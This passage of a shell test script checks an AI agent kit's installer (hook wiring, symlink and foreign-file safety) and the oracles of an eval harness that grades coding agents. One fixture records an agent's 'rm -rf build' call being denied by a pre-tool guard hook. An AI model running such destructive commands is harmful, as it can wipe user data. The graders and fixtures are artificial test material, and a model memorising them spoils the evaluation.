    && pass "G8 an unreadable hooks.json is left untouched and named" || bad "G8 unreadable hooks.json handled wrongly: $o"
  # G8a: a file named agent-kit-check.py that is not the kit's launcher is never overwritten or removed, and
  # then the hook is not wired (it would call someone else's file). The progress hook has a launcher of
  # its own, so it still is.
  rm -rf "$g"; home_; printf 'mine\n' > "$g/.gemini/config/agent-kit-check.py"; su 1
  [ "$(cat "$g/.gemini/config/agent-kit-check.py")" = mine ] && [ "$(hk "$(HJ)" "sorted(d)")" = "['the-agent-kit-progress']" ] && has 'launcher' "$(printf '%s' "$o" | grep '!')" \
    && pass "G8a a foreign agent-kit-check.py is left alone and the hook is not wired to it" || bad "G8a foreign launcher overwritten or wired: $o"
  src=0; o=$(env HOME="$g" USERPROFILE="$G" AGENT_KIT_APPLY=1 sh "$KIT/install.sh" uninstall </dev/null 2>&1) || src=$?
  [ "$(cat "$g/.gemini/config/agent-kit-check.py")" = mine ] && pass "G8a uninstall does not remove a launcher that is not the kit's" || bad "G8a undo removed a foreign file"
  rm -rf "$g"; home_; vic=$(mktemp -d); printf '{"keep":"me"}\n' > "$vic/victim.json"
  if MSYS=winsymlinks:nativestrict ln -s "$vic/victim.json" "$(HJ)" 2>/dev/null && [ -L "$(HJ)" ]; then
    su 1
    [ "$(cat "$vic/victim.json")" = '{"keep":"me"}' ] && has 'symlink' "$(printf '%s' "$o" | grep '!')" \
      && pass "G8b a symlinked hooks.json is not written through, and the run says so" || bad "G8b wrote through a symlink: $(cat "$vic/victim.json")"
  else pass "G8b (this platform cannot create symlinks; skipped)"; fi
  rm -rf "$g" "$vic"
  # G9: no hooks.json yet -> created with just the kit's hook. No Antigravity on the machine -> nothing made.
  home_; su 1
  [ "$(hk "$(HJ)" "sorted(d)")" = "['the-agent-kit-check', 'the-agent-kit-progress']" ] && pass "G9 no hooks.json yet: created with only the kit's hooks" || bad "G9 fresh hooks.json wrong: $(cat "$(HJ)" 2>/dev/null)"
  # G10: check says whether it is wired (a missing hook is a NOTE with the fix, not a FAIL).
  d=$(cd "$g" && HOME="$g" USERPROFILE="$G" sh "$KIT/install.sh" check 2>&1)
  has 'WARN: .*machine-wide' "$d" && bad "G10 check complains although everything is in place" || pass "G10 check is quiet when the Antigravity check is wired"
  printf '{}\n' > "$(HJ)"
  d=$(cd "$g" && HOME="$g" USERPROFILE="$G" sh "$KIT/install.sh" check 2>&1)
  has 'machine-wide entries.*gemini.*install.sh' "$d" && pass "G10b check notes the Antigravity check is not wired and what to run" || bad "G10b check silent about an unwired Antigravity check"
  rm -rf "$g"
  # G11: --print prints the hook for a hand merge and writes nothing under ~/.gemini.
  g=$(mktemp -d) || exit 2; G=$(wq "$g"); mkdir -p "$g/.gemini/config"
  o=$(HOME="$g" USERPROFILE="$G" sh "$KIT/install.sh" --print 2>&1)
  has '{"SessionStart":' "$o" && has 'agent-kit-check.py' "$o" && [ ! -e "$g/.gemini/config/hooks.json" ] \
    && pass "G11 --print prints the Antigravity hook and writes none of it" || bad "G11 --print omits or wrote the Antigravity hook"
  rm -rf "$g"
else
  bad "no python - the Antigravity session-start check NOT tested"
fi

# H1-H5: the eval harness's own oracles. Both were silently wrong until 2026-09-27: provider errors
# scored as ordinary FAILs, and a red-then-fix run scored as "edited before any failing test".
# The functions are lifted out of run.sh so the checks run offline, with no agent and no tokens.
(
  eval "$(sed -n '/^events_error() {/,/^}/p;/^trace_check() {/,/^}/p;/^ag_field() {/,/^}/p;/^agy_turn() {/,/^}/p' "$KIT/test/adherence/run.sh")"
  hf="$KIT/test/adherence/harness-fixtures"; spec='red-before-edit: (node --test|npm test)'
  case "$(events_error "$hf/codex-usage-limit.jsonl" codex)" in *"usage limit"*) pass "H1 codex usage limit read as a provider error" ;; *) bad "H1 codex usage limit NOT detected" ;; esac
  case "$(events_error "$hf/claude-session-limit.jsonl" claude)" in *"session limit"*) pass "H2 claude session limit read as a provider error" ;; *) bad "H2 claude session limit NOT detected" ;; esac
  case "$(trace_check "$hf/claude-red-then-edit.jsonl" claude "$spec")" in OK*) pass "H3 red run then source edit passes the trace" ;; *) bad "H3 red-then-edit FAILED the trace" ;; esac
  case "$(trace_check "$hf/claude-edit-after-green.jsonl" claude "$spec")" in FAIL*) pass "H4 edit after a green run ('# fail 0') fails the trace" ;; *) bad "H4 edit after a green run PASSED the trace" ;; esac
  case "$(trace_check "$hf/codex-piped-red.jsonl" codex "$spec")" in OK*) pass "H5 codex piped red run (exit 0) is read as red" ;; *) bad "H5 codex piped red run read as green" ;; esac
  # H6-H10: the Antigravity arm reads agy's stream-json, which carries no exit codes.
  ag="$hf/antigravity-edit-after-green.jsonl"
  case "$(trace_check "$ag" antigravity "$spec")" in FAIL*money.js*) pass "H6 antigravity edit after a green run fails the trace" ;; *) bad "H6 antigravity edit after a green run PASSED the trace" ;; esac
  case "$(trace_check "$hf/antigravity-red-then-edit.jsonl" antigravity "$spec")" in OK) pass "H7 antigravity piped red run then source edit passes the trace" ;; *) bad "H7 antigravity red-then-edit FAILED the trace" ;; esac
  m=$(ag_field "$ag" messages)
  if [ -z "$(events_error "$ag" antigravity)" ] && has 'run_command] rm -rf build -> ERROR: tool call denied by pre-tool hook' "$m" && has '^Fixed rounding in lib/money.js. The rm' "$m"; then
    pass "H8 antigravity denied tool call reaches the judge transcript and is not a provider error"
  else bad "H8 antigravity transcript or provider-error read wrong: $(events_error "$ag" antigravity) / $m"; fi
  u=$(ag_field "$ag" usage | tr '\t' ',')
  [ "$u" = "1,4,1,51234,812,40100,," ] && pass "H9 antigravity usage: turns, tool calls, edits, tokens in/out, cache read" || bad "H9 antigravity usage read as '$u'"
  [ "$(ag_field "$ag" thread)" = "0b7e5c1a-4f2d-4a8e-9c3b-2d1f6e8a9b10" ] && pass "H10 antigravity conversation id read for resuming later turns" || bad "H10 antigravity conversation id not read"
  # H11: agy can keep running after its final result event (seen live: a finished cell sat out the whole
  # 600 s budget and was scored TIMEOUT). The turn must end when the result arrives, and a genuinely
  # hung agy that never prints one must still be cut at the budget with the timeout's own exit code.
  fb=$(mktemp -d); mkdir "$fb/bin" "$fb/w"
  printf '#!/bin/sh\nprintf "%%s\\n" '"'"'{"event":"init","conversation_id":"c1"}'"'"' '"'"'{"event":"result","result":{"status":"SUCCESS","response":"done"}}'"'"'\nsleep 60\n' > "$fb/bin/agy"
  printf '#!/bin/sh\nsleep 60\n' > "$fb/bin/agy-hang"
  chmod +x "$fb/bin/agy" "$fb/bin/agy-hang"
  t0=$(date +%s); ( PATH="$fb/bin:$PATH"; TIMEOUT=40; mflag=""; eflag=""; cflag=""; err="$fb/err"; : > "$err"; : > "$fb/pf"
      agy_turn "$fb/w" "$fb/pf" "$fb/ev"; echo "$?" > "$fb/rc" ); t1=$(date +%s)
  [ "$(cat "$fb/rc")" = 0 ] && [ $((t1 - t0)) -lt 25 ] && grep -q '"event":"result"' "$fb/ev" \
    && pass "H11 an agy that lingers after its result is ended at once (took $((t1 - t0)) s), exit 0" \
    || bad "H11 a lingering agy was not ended promptly (rc=$(cat "$fb/rc" 2>/dev/null), $((t1 - t0)) s)"
  cp "$fb/bin/agy-hang" "$fb/bin/agy"
  t0=$(date +%s); ( PATH="$fb/bin:$PATH"; TIMEOUT=6; mflag=""; eflag=""; cflag=""; err="$fb/err"; : > "$fb/ev"
      agy_turn "$fb/w" "$fb/pf" "$fb/ev"; echo "$?" > "$fb/rc" ); t1=$(date +%s)
  [ "$(cat "$fb/rc")" = 124 ] && [ $((t1 - t0)) -lt 20 ] \
    && pass "H12 an agy that never answers is cut at the budget with the timeout exit code" \
    || bad "H12 a hung agy was not cut at the budget (rc=$(cat "$fb/rc" 2>/dev/null), $((t1 - t0)) s)"
  rm -rf "$fb"
  # H13: a case's cleanup.sh runs from scrub, in the sandbox, before the folder is removed; a failing one
  # neither aborts the cell nor stops the removal. Case 41 starts a real server, so this must hold.
  eval "$(sed -n '/^scrub() {/,/^}/p' "$KIT/test/adherence/run.sh")"
  cb=$(mktemp -d); mkdir "$cb/case" "$cb/w"
  printf 'pwd > "%s/ran"\nexit 1\n' "$cb" > "$cb/case/cleanup.sh"
  cdir="$cb/case"; KEEP=0; scrub "$cb/w"; src=$?
  [ -s "$cb/ran" ] && [ ! -d "$cb/w" ] && [ "$src" -eq 0 ] \
    && pass "H13 case cleanup.sh runs before the sandbox is removed, and its failure is ignored" \
    || bad "H13 cleanup.sh not run, or its failure broke scrub (rc=$src)"
  rm -rf "$cb"
  # H15: a case may widen the sandbox's command allowlist with an `allow` file (one pattern per line, `#`
  # comments), so a case about ports and processes can look at them. No file, no change.
  eval "$(sed -n '/^case_allow() {/,/^}/p' "$KIT/test/adherence/run.sh")"
  ca=$(mktemp -d); printf '# diagnostics only\nBash(netstat:*)\n\nBash(taskkill /PID:*)\n' > "$ca/allow"; mkdir "$ca/none"
  [ "$(case_allow "$ca")" = "Bash(netstat:*),Bash(taskkill /PID:*)" ] && [ -z "$(case_allow "$ca/none")" ] \
    && pass "H15 a case's allow file extends the allowlist; a case without one adds nothing" \
    || bad "H15 case_allow wrong: [$(case_allow "$ca")] / [$(case_allow "$ca/none")]"
  rm -rf "$ca"
  # H14: case 41's cleanup.sh must only remove the fixture's own server (a `node server.js`), never another
  # program that happens to listen in its port range, such as a developer's real service.
  if command -v node >/dev/null 2>&1; then
    cb=$(mktemp -d); bp=38421
    printf 'const s=require("http").createServer((q,r)=>r.end("bystander")); s.listen(%s,"127.0.0.1",()=>require("fs").writeFileSync(process.argv[2],String(process.pid))); setInterval(()=>{},1000);\n' "$bp" > "$cb/by.js"
    node "$cb/by.js" "$cb/by.pid" >/dev/null 2>&1 &
    n=0; while [ ! -s "$cb/by.pid" ] && [ $n -lt 50 ]; do sleep 0.2; n=$((n+1)); done
    sh "$KIT/test/adherence/cases/41-no-duplicate-servers/cleanup.sh" >/dev/null 2>&1
    sleep 1
    if node -e 'require("http").get({host:"127.0.0.1",port:+process.argv[1]},r=>{process.exit(0)}).on("error",()=>process.exit(1))' "$bp" 2>/dev/null; then
      pass "H14 case 41 cleanup leaves another program in its port range alone"
    else
      bad "H14 case 41 cleanup killed a bystander server on port $bp"
    fi
    bpid=$(cat "$cb/by.pid" 2>/dev/null); [ -n "$bpid" ] && { taskkill //F //PID "$bpid" >/dev/null 2>&1 || kill "$bpid" 2>/dev/null; }
    rm -rf "$cb"
  fi
) | tee "$w.h"; grep -q '^FAIL' "$w.h" 2>/dev/null && fail=1; rm -f "$w.h"

# H16-H23: the speed measurement. A true vanilla Claude arm (its own config folder), the duration columns,
# the last turn's telemetry, a rotating arm order and the panel file. Canned events only; no agent runs.
(
  eval "$(sed -n '/^claude_field() {/,/^}/p;/^record_row() {/,/^}/p;/^rotate_arms() {/,/^}/p;/^vanilla_check() {/,/^}/p;/^vanilla_reset() {/,/^}/p;/^vanilla_lock() {/,/^}/p;/^panel_ids() {/,/^}/p' "$KIT/test/adherence/run.sh")"
  hf="$KIT/test/adherence/harness-fixtures"
  u=$(claude_field "$hf/claude-vanilla-probe.jsonl" usage | tr '\t' ',')
  [ "$u" = "1,0,0,2,4,18182,6982,0.0316084,2883,2779,2858" ] \
    && pass "H16 claude usage: the usual eight columns, then duration_ms, duration_api_ms, ttft_ms" || bad "H16 claude usage read as '$u'"
  u=$(claude_field "$hf/claude-vanilla-probe.jsonl" usage "$hf/claude-resumed-turn2.jsonl" "$hf/no-such-turn.jsonl" | tr '\t' ',')
  # Turn 1 (1 turn, 2 in, 4 out, 18182 read, 6982 written, 2883 ms) plus turn 2 (3 turns, 6, 210, 52000, 7300,
  # 9120 ms): tokens, turns and durations add up, cost is the last result's session total, ttft the first's.
  [ "$u" = "4,1,1,8,214,70182,14282,0.0612,12003,10783,2858" ] \
    && pass "H17 a resumed case adds up every turn's tokens, turns and durations; cost from the last result, ttft from the first" || bad "H17 multi-turn usage read as '$u'"
  rb=$(mktemp -d); TSV="$rb/r.tsv"; TOOL=claude; MODEL=sonnet; EFFORT=medium; JUDGE=opus
  record_row 02-x vanilla 1 PASS 40 0 "$(printf '1\t2\t3\t4\t5\t6\t7\t8\t2883\t2779\t2858')" none
  TOOL=codex; record_row 02-x with 1 PASS 40 0 "$(printf '1\t2\t3\t4\t5\t6\t7\t8')" t1
  [ "$(awk -F'\t' '{print NF}' "$TSV" | sort -u)" = 22 ] \
    && [ "$(awk -F'\t' 'NR==1{print $19 "|" $20 "|" $21 "|" $22}' "$TSV")" = "none|2883|2779|2858" ] \
    && [ "$(awk -F'\t' 'NR==2{print $19 "|" $20 $21 $22}' "$TSV")" = "t1|" ] \
    && pass "H18 a TSV row ends with the three duration columns, empty for tools that report none" || bad "H18 record_row wrote: $(cat "$TSV")"
  rm -rf "$rb"
  [ "$(rotate_arms with,current,vanilla 1)|$(rotate_arms with,current,vanilla 2)|$(rotate_arms with,current,vanilla 3)|$(rotate_arms with,current,vanilla 4)|$(rotate_arms with,without 2)" \
    = "with current vanilla|current vanilla with|vanilla with current|with current vanilla|without with" ] \
    && pass "H19 the arm order rotates by run number and wraps" || bad "H19 rotate_arms wrong"
  vb=$(mktemp -d); vd="$vb/a dir/.claude-vanilla"; mkdir -p "$vd"
  m=$(vanilla_check "$vb/missing"); r1=$?
  m2=$(vanilla_check "$vd"); r2=$?
  printf '{}' > "$vd/.credentials.json"
  printf '{"disableClaudeAiConnectors":true,"syncClaudeAiSkills":false}' > "$vd/settings.json"
  m3=$(vanilla_check "$vd"); r3=$?
  printf '{"disableClaudeAiConnectors":true,"syncClaudeAiSkills":true,"syncClaudeAiPlugins":false}' > "$vd/settings.json"
  m4=$(vanilla_check "$vd"); r4=$?
  printf '{"disableClaudeAiConnectors":true,"syncClaudeAiSkills":false,"syncClaudeAiPlugins":false}' > "$vd/settings.json"
  before=$(find "$vd" | sort); m5=$(vanilla_check "$vd"); r5=$?; after=$(find "$vd" | sort)
  [ "$r1" -ne 0 ] && has 'AGENT_KIT_VANILLA_DIR' "$m" && [ "$r2" -ne 0 ] && has '.credentials.json' "$m2" \
    && [ "$r3" -ne 0 ] && has 'syncClaudeAiPlugins' "$m3" && [ "$r4" -ne 0 ] && has 'syncClaudeAiSkills' "$m4" \
    && [ "$r5" -eq 0 ] && [ -z "$m5" ] && [ "$before" = "$after" ] \
    && pass "H20 the vanilla folder is refused unless it has a login and the three claude.ai sync settings off; nothing is created" \
    || bad "H20 vanilla_check wrong: [$r1 $r2 $r3 $r4 $r5] $m / $m2 / $m3 / $m4 / $m5"
  mkdir -p "$vd/projects/p" "$vd/sessions" "$vd/plugins"; : > "$vd/history.jsonl"; : > "$vd/.claude.json"
  vanilla_reset "$vd"
  [ ! -e "$vd/projects" ] && [ ! -e "$vd/sessions" ] && [ ! -e "$vd/history.jsonl" ] \
    && [ -f "$vd/.credentials.json" ] && [ -f "$vd/settings.json" ] && [ -f "$vd/.claude.json" ] \
    && pass "H21 between cells projects/, sessions/ and history.jsonl go; the login and settings stay (path with a space)" \
    || bad "H21 vanilla_reset left or removed the wrong things: $(find "$vd" | sort | tr '\n' ' ')"
  vanilla_lock "$vd" >/dev/null 2>&1; l1=$?
  m=$(vanilla_lock "$vd" 2>&1); l2=$?
  rm -rf "$vd/.harness-lock"; mkdir "$vd/.harness-lock"; echo 999999 > "$vd/.harness-lock/pid"
  vanilla_lock "$vd" >/dev/null 2>&1; l3=$?
  [ "$l1" -eq 0 ] && [ "$l2" -ne 0 ] && has 'another' "$m" && [ "$l3" -eq 0 ] \
    && pass "H22 a second run cannot share the vanilla folder; a lock left by a dead run is taken over" \
    || bad "H22 vanilla_lock wrong: $l1 $l2 $l3 $m"
  rm -rf "$vb"
  pc=$(mktemp -d); mkdir "$pc/cases" "$pc/cases/02-a" "$pc/cases/16-b"
  printf '# a comment\n\n02-a  \n  16-b\n# 99-later\n' > "$pc/ok.txt"; printf '02-a\n77-typo\n' > "$pc/bad.txt"
  ids=$(panel_ids "$pc/ok.txt" "$pc/cases" | tr '\n' ','); m=$(panel_ids "$pc/bad.txt" "$pc/cases" 2>&1); rb=$?; panel_ids "$pc/none.txt" "$pc/cases" >/dev/null 2>&1; rn=$?
  [ "$ids" = "02-a,16-b," ] && [ "$rb" -ne 0 ] && has '77-typo' "$m" && [ "$rn" -ne 0 ] \
    && pass "H23 a panel file lists case ids; comments and blanks are skipped; an unknown id or a missing file stops the run" \
    || bad "H23 panel_ids wrong: [$ids] rc $rb/$rn $m"
  rm -rf "$pc"
  # H24: a case's check.sh grades the sandbox without the judge; anything but a PASS or FAIL line is an ERROR.
  eval "$(sed -n '/^case_check() {/,/^}/p' "$KIT/test/adherence/run.sh")"
  cc=$(mktemp -d); mkdir "$cc/case" "$cc/w"; echo "slop" > "$cc/w/out.md"
  printf 'n=$(grep -c slop out.md)\n[ "$n" -eq 0 ] && echo "PASS 0 tells" || echo "FAIL $n tells"\n' > "$cc/case/check.sh"
  v1=$(case_check "$cc/w" "$cc/case" 2>/dev/null); : > "$cc/w/out.md"; v2=$(case_check "$cc/w" "$cc/case" 2>/dev/null)
  echo 'echo oops' > "$cc/case/check.sh"; v3=$(case_check "$cc/w" "$cc/case" 2>/dev/null)
  [ "$v1" = "FAIL 1 tells" ] && [ "$v2" = "PASS 0 tells" ] && has 'ERROR' "$v3" \
    && pass "H24 a case's check.sh grades in the sandbox; output that is not PASS or FAIL is an ERROR" \
    || bad "H24 case_check wrong: [$v1] [$v2] [$v3]"
  rm -rf "$cc"
  # H25: the two counting cases grade canned drafts: tells counted, code skipped, a missing file fails.
  cs="$KIT/test/adherence/cases"; cc=$(mktemp -d); mkdir "$cc/services"
  printf '# envcheck \342\200\224 a robust tool\n\n## Overview\n\nIt serves as a pivotal guard.\n\n```sh\nenvcheck --file robust.env\n```\n\nUse `--seamless`.\n' > "$cc/README.md"
  p1=$(cd "$cc" && sh "$cs/47-prose-tells/check.sh" | head -1)
  printf '# envcheck\n\nExits 1 when a variable in `.env.example` is unset. Navigation links below.\n\n```sh\nenvcheck --json\n```\n' > "$cc/README.md"
  p2=$(cd "$cc" && sh "$cs/47-prose-tells/check.sh" | head -1); rm "$cc/README.md"
  p3=$(cd "$cc" && sh "$cs/47-prose-tells/check.sh" | head -1)
  # Dash stand-ins count; bullets, a table's empty cell, a hyphenated word and inline code do not. A
  # curly apostrophe does not hide a stock phrase.
  printf '# envcheck\n\nIt checks variables - fast and quiet. Fast -- always.\n\n- one\n  - two\n\n| a | - |\n\nInstall -> run the pre-commit hook, or `a - b`. It\342\200\231s worth noting.\n' > "$cc/README.md"
  p4=$(cd "$cc" && sh "$cs/47-prose-tells/check.sh" | head -1); rm "$cc/README.md"
  printf 'f() {\n  // Step 1: Validate input\n  // ===== Main logic =====\n  return 1;\n} // end f\n' > "$cc/services/refunds.js"
  c1=$(cd "$cc" && sh "$cs/48-generated-comment-tells/check.sh" | head -1)
  printf 'f() {\n  // Refunds past paidMinor would make the ledger negative.\n  return 1;\n}\n' > "$cc/services/refunds.js"
  c2=$(cd "$cc" && sh "$cs/48-generated-comment-tells/check.sh" | head -1)
  [ "$p1" = "FAIL 5 prose tells (old 2, new 3, dash 0)" ] && [ "$p2" = "PASS 0 prose tells (old 0, new 0, dash 0)" ] && has 'FAIL' "$p3" \
    && [ "$p4" = "FAIL 4 prose tells (old 1, new 0, dash 3)" ] \
    && [ "$c1" = "FAIL 3 comment tells" ] && [ "$c2" = "PASS 0 comment tell(s)" ] \
    && pass "H25 cases 47 and 48 count prose and comment tells, skip code, and fail a missing file" \
    || bad "H25 counting cases wrong: [$p1] [$p2] [$p3] [$p4] [$c1] [$c2]"
  rm -rf "$cc"
  # H26: the sandbox gets each skill whole, as install_skills copies it; references/ was once left behind.
  eval "$(sed -n '/^deploy_skills() {/,/^}/p' "$KIT/test/adherence/run.sh")"
  ds=$(mktemp -d); deploy_skills "$KIT" "$ds"
  [ -s "$ds/.claude/skills/writing-docs/SKILL.md" ] && [ -s "$ds/.claude/skills/writing-docs/references/prose-tells.md" ] \
    && [ -s "$ds/.claude/skills/generating-reports/references/design.md" ] \
    && pass "H26 the eval sandbox gets each skill whole, references/ included" \
    || bad "H26 deploy_skills left skill files behind: $(cd "$ds" && find . -type f | tr '\n' ' ')"
  rm -rf "$ds"
) | tee "$w.h"; grep -q '^FAIL' "$w.h" 2>/dev/null && fail=1; rm -f "$w.h"

# ---------- real terminal ----------
# Everything above runs without a terminal. util-linux script gives the installer a real pseudo-terminal, and
# what is piped into script is typed into it: the terminal-only paths (the banner, the compact view, the
# live question, an agent's shell on a terminal) run as a person or an agent would meet them.
echo "== real terminal (needs util-linux script) =="
if ! script --version 2>/dev/null | grep -q util-linux; then
  echo "SKIP: no util-linux script here, the real-terminal cases did not run"
else
  rt=$(mktemp -d) || exit 2
  esc=$(printf '\033')
  # The screen as text: carriage returns (spinner redraws) become line breaks, escape codes go.
  rt_txt() { tr '\r' '\n' < "$1" | sed "s/${esc}\\[[0-9;?]*[A-Za-z]//g"; }
  rt_new() {  # $1 = name -> a fresh home and git project at $rt/$1
    mkdir -p "$rt/$1/home/.claude" "$rt/$1/proj" && (cd "$rt/$1/proj" && git init -q) || exit 2
  }
  rt_run() {  # $1 = name, $2 = the command typed at the pty's shell, then extra VAR=value -> $rt/$1/out
    n_=$1; c_=$2; shift 2
    (cd "$rt/$n_/proj" && env -u CLAUDE_CODE_CHILD_SESSION -u CODEX_THREAD_ID -u ANTIGRAVITY_CONVERSATION_ID \
      -u AGENT_KIT_UI -u AGENT_KIT_APPLY -u NO_COLOR -u AGENT_KIT_BANNER -u COLUMNS \
      HOME="$rt/$n_/home" TERM=xterm KITP="$KIT" RTD="$rt/$n_" "$@" script -qec "$c_" /dev/null) > "$rt/$n_/out" 2>&1
  }
  # Typed answers wait at the pty until the install reads them; the feeder stays open until it is done, so
  # script never sees the end of its input mid-run (bounded: two minutes).
  rt_feed() {  # $1 = name, then the lines to type
    f_=$1; shift
    for l_ in "$@"; do printf '%s\n' "$l_"; sleep 3; done
    i_=0; while [ ! -f "$rt/$f_/done" ] && [ "$i_" -lt 120 ]; do sleep 1; i_=$((i_ + 1)); done
  }
  rt_new t1
  rt_run t1 'sh "$KITP/install.sh" check; echo "RC=$?"'; o=$(rt_txt "$rt/t1/out"); t1rc=$(printf '%s\n' "$o" | sed -n 's/^RC=//p')
  grep -q "$esc" "$rt/t1/out" && has 'RULES + GUARDRAILS' "$o" && has 'passed' "$o" && ! has '^  OK:' "$o" \
    && pass "T1 a person's terminal gets the banner and the compact view" \
    || bad "T1 a real terminal did not get the compact view: $(printf '%s\n' "$o" | grep -v '^ *$' | head -12)"
  rt_run t1 'sh "$KITP/install.sh" check; echo "RC=$?"' CODEX_THREAD_ID=x; o=$(rt_txt "$rt/t1/out")
  ! grep -q "$esc" "$rt/t1/out" && ! has 'RULES + GUARDRAILS' "$o" && has '^  OK:' "$o" && [ -n "$t1rc" ] && has "^RC=$t1rc" "$o" \
    && pass "T2 an agent's shell gets plain text even on a terminal, and its check exits as a person's does" \
    || bad "T2 an agent's shell on a terminal was styled, or its check exited otherwise (person's rc=$t1rc): $(printf '%s\n' "$o" | grep 'RC=\|FAIL' | head -4)"
  rt_new t3
  rt_feed t3 d y | rt_run t3 'sh "$KITP/install.sh" install; echo "RC=$?"; touch "$RTD/done"'; o=$(rt_txt "$rt/t3/out")
  between=$(printf '%s\n' "$o" | awk '/Apply these changes\?/ { n++; next } n == 1' | grep -c '+ add .*command-guard.py' || true)
  [ "$(printf '%s\n' "$o" | grep -o 'Apply these changes?' | wc -l | tr -d ' ')" = 2 ] && [ "$between" -ge 1 ] \
    && grep -q 'command-guard.py' "$rt/t3/home/.claude/settings.json" 2>/dev/null && has '^RC=0' "$o" \
    && pass "T3 at the live question d lists every change and asks again, then y applies them" \
    || bad "T3 the live question went wrong (between=$between): $(printf '%s\n' "$o" | grep -n 'Apply\|RC=\|Nothing' | head -6)"
  rt_new t4; rt_new t4p
  rt_feed t4 n | rt_run t4 'sh "$KITP/install.sh" install; echo "RC=$?"; touch "$RTD/done"'; o=$(rt_txt "$rt/t4/out")
  prc=0; (cd "$rt/t4p/proj" && env -u AGENT_KIT_APPLY HOME="$rt/t4p/home" sh "$KIT/install.sh" install </dev/null >/dev/null 2>&1) || prc=$?
  has 'Nothing changed' "$o" && ! grep -q 'command-guard.py' "$rt/t4/home/.claude/settings.json" 2>/dev/null && has "^RC=$prc\$" "$o" \
    && pass "T4 n at the live question changes nothing, with the exit code of a plain no" \
    || bad "T4 a no at the live question was wrong (plain rc=$prc): $(printf '%s\n' "$o" | grep -n 'Nothing\|RC=' | head -4)"
  rm -rf "$rt"
fi

echo "---"
[ "$fail" -eq 0 ] && echo "ALL PASS" || echo "FAILURES PRESENT"
exit "$fail"
